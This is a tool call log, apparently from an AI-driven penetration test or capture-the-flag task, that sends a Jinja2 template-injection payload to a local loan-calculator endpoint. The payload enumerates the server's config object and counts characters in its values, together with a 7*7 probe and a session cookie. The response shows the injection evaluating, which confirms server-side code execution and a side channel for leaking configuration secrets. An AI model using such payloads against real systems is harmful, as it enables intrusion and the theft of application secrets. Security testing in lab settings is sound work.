# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: config_value_brace_and_length_
- **Call ID**: 3JDEHGhac2tv50JnhNkVmA61vcI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set t=0%}{%for k in config%}{%set v=(('%(' + k + ')s') % config) ~ ''%}{%for c in v%}{%set t=t+1%}{%endfor%}{%if '{' in v%}{%print(2)%}{%endif%}{%endfor%}{%print(t)%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (632 bytes):
GET /total_loan_payments?principal=%7B%25set+t%3D0%25%7D%7B%25for+k+in+config%25%7D%7B%25set+v%3D%28%28%27%25%28%27+%2B+k+%2B+%27%29s%27%29+%25+config%29+~+%27%27%25%7D%7B%25for+c+in+v%25%7D%7B%25set+t%3Dt%2B1%25%7D%7B%25endfor%25%7D%7B%25if+%27%7B%27+in+v%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%28t%29%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 190ns, connect: 530.276µs, server: 14.623177ms, total: 16.516673ms
[info] response: HTTP/1.1 200 OK (body size: 136)
[info] response packet [size:379] saved to /home/djx/yakit-projects/temp/http-response-3933316709.txt
[info] response packet (379 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:25:49 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 136


        { "loan_principal": "22049" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
